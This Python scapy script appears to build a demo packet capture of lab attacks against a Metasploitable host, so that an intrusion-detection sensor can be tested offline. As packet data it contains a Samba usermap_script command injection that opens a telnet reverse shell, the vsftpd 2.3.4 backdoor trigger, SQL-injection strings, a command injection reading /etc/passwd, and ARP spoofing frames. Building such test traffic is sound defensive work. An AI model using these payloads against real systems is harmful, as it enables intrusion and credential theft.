#!/usr/bin/env python3
"""
Builds demo.pcap containing the network side of the lab attacks, so the
network sensor can be tested/demoed offline:

  python3 tools/make_demo_pcap.py            # writes demo.pcap
  python3 sentinel.py ingest-pcap demo.pcap

Contains: ARP sweep, ARP spoofing, nmap SYN scan, nmap -O style probes,
vsftpd 2.3.4 backdoor + shell on 6200, Samba usermap_script + reverse shell
on 4444, FTP brute force (530 replies) + success, DVWA SQLi over HTTP,
cleartext HTTP login (credential harvester), dirb 404 storm.
"""
import sys
import time

from scapy.all import Ether, ARP, IP, TCP, Raw, wrpcap

KALI, KALI_MAC = "192.168.56.102", "08:00:27:aa:aa:aa"
MSF, MSF_MAC = "192.168.56.101", "08:00:27:bb:bb:bb"
GW, GW_MAC = "192.168.56.1", "0a:00:27:00:00:00"
pk = []
t = [time.time() - 600]


def add(p, dt=0.01):
    t[0] += dt
    p.time = t[0]
    pk.append(p)


def tcp(src, dst, sport, dport, flags="PA", data=b"", smac=KALI_MAC, dmac=MSF_MAC, dt=0.01, window=8192, options=None):
    p = Ether(src=smac, dst=dmac) / IP(src=src, dst=dst) / TCP(sport=sport, dport=dport, flags=flags, window=window,
                                                              options=options or [])
    if data:
        p = p / Raw(load=data)
    add(p, dt)


# 1. ARP baseline + sweep (netdiscover / nmap -sn)
add(Ether(src=GW_MAC, dst=MSF_MAC) / ARP(op=2, psrc=GW, hwsrc=GW_MAC, pdst=MSF))
add(Ether(src=MSF_MAC, dst=GW_MAC) / ARP(op=2, psrc=MSF, hwsrc=MSF_MAC, pdst=GW))
add(Ether(src=KALI_MAC, dst=GW_MAC) / ARP(op=2, psrc=KALI, hwsrc=KALI_MAC, pdst=GW))
for i in range(2, 40):
    add(Ether(src=KALI_MAC, dst="ff:ff:ff:ff:ff:ff") / ARP(op=1, psrc=KALI, hwsrc=KALI_MAC, pdst=f"192.168.56.{i}"), 0.02)

# 2. nmap -sS (raw SYN probes: window 1024, MSS option only = nmap fingerprint)
for port in list(range(1, 1025, 7)):
    tcp(KALI, MSF, 45000, port, "S", dt=0.002, window=1024, options=[("MSS", 1460)])
# 3. nmap -O probes (NULL, FIN, XMAS, SYN+FIN)
for fl in ["", "F", "FPU", "SF", "", "FPU"]:
    tcp(KALI, MSF, 45001, 80, fl, dt=0.01)

# 4. vsftpd 2.3.4 backdoor
t[0] += 30
tcp(KALI, MSF, 40001, 21, "S")
tcp(MSF, KALI, 21, 40001, "PA", b"220 (vsFTPd 2.3.4)\r\n", MSF_MAC, KALI_MAC)
tcp(KALI, MSF, 40001, 21, "PA", b"USER nergal:)\r\n")
tcp(KALI, MSF, 40001, 21, "PA", b"PASS 1234\r\n")
tcp(KALI, MSF, 40002, 6200, "S", dt=1)
tcp(KALI, MSF, 40002, 6200, "PA", b"id\n")
tcp(MSF, KALI, 6200, 40002, "PA", b"uid=0(root) gid=0(root)\n", MSF_MAC, KALI_MAC)

# 5. Samba usermap_script (username in UTF-16) + reverse shell to 4444
t[0] += 30
evil = "/=`nohup sh -c '(sleep 4094|telnet 192.168.56.102 4444|while : ; do sh && break; done 2>&1|telnet 192.168.56.102 4444 >/dev/null 2>&1 &)'`"
tcp(KALI, MSF, 40010, 139, "S")
tcp(KALI, MSF, 40010, 139, "PA", b"\x00\x00\x01\x00\xffSMBs" + b"\x00" * 30 + evil.encode("utf-16-le"))
tcp(MSF, KALI, 50000, 4444, "S", smac=MSF_MAC, dmac=KALI_MAC, dt=0.5)
tcp(KALI, MSF, 4444, 50000, "PA", b"whoami\n", dt=0.5)

# 6. FTP brute force with hydra (16 connections, 530 replies) then success
t[0] += 30
for i in range(16):
    sp = 41000 + i
    tcp(KALI, MSF, sp, 21, "S")
    tcp(KALI, MSF, sp, 21, "PA", f"USER user{i}\r\n".encode())
    tcp(KALI, MSF, sp, 21, "PA", b"PASS password123\r\n")
    tcp(MSF, KALI, 21, sp, "PA", b"530 Login incorrect.\r\n", MSF_MAC, KALI_MAC)
tcp(KALI, MSF, 41100, 21, "PA", b"USER msfadmin\r\n")
tcp(KALI, MSF, 41100, 21, "PA", b"PASS msfadmin\r\n")
tcp(MSF, KALI, 21, 41100, "PA", b"230 Login successful.\r\n", MSF_MAC, KALI_MAC)

# 7. DVWA SQLi + cleartext login over HTTP
t[0] += 30


def http(path, ua="Mozilla/5.0 Firefox/128.0"):
    return (f"GET {path} HTTP/1.1\r\nHost: {MSF}\r\nUser-Agent: {ua}\r\nCookie: security=low; PHPSESSID=abc\r\n\r\n").encode()


tcp(KALI, MSF, 42000, 80, "PA", b"POST /dvwa/login.php HTTP/1.1\r\nHost: 192.168.56.101\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=admin&password=password&Login=Login")
for p in ["1%27+OR+%271%27%3D%271", "1%27+UNION+SELECT+user%2C+password+FROM+users%23", "1%27+AND+SLEEP%285%29%23"]:
    tcp(KALI, MSF, 42001, 80, "PA", http(f"/dvwa/vulnerabilities/sqli/?id={p}&Submit=Submit"))
for i in range(20):
    tcp(KALI, MSF, 42002, 80, "PA", http(f"/dvwa/vulnerabilities/sqli/?id=1%20AND%20{i}={i}&Submit=Submit", "sqlmap/1.8.4#stable (https://sqlmap.org)"))
tcp(KALI, MSF, 42003, 80, "PA", http("/dvwa/vulnerabilities/exec/?ip=127.0.0.1;cat%20/etc/passwd"))

# 8. dirb -> 404 storm
for i in range(35):
    tcp(KALI, MSF, 42100, 80, "PA", http(f"/word{i}/", "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1) dirb"), dt=0.05)
    tcp(MSF, KALI, 80, 42100, "PA", b"HTTP/1.1 404 Not Found\r\nContent-Length: 0\r\n\r\n", MSF_MAC, KALI_MAC, dt=0.05)

# 9. ARP spoofing (bettercap): Kali claims the gateway IP and the victim IP
t[0] += 30
for _ in range(5):
    add(Ether(src=KALI_MAC, dst=MSF_MAC) / ARP(op=2, psrc=GW, hwsrc=KALI_MAC, pdst=MSF), 1)
    add(Ether(src=KALI_MAC, dst=GW_MAC) / ARP(op=2, psrc=MSF, hwsrc=KALI_MAC, pdst=GW), 0.1)

out = sys.argv[1] if len(sys.argv) > 1 else "demo.pcap"
wrpcap(out, pk)
print(f"wrote {len(pk)} packets to {out}")
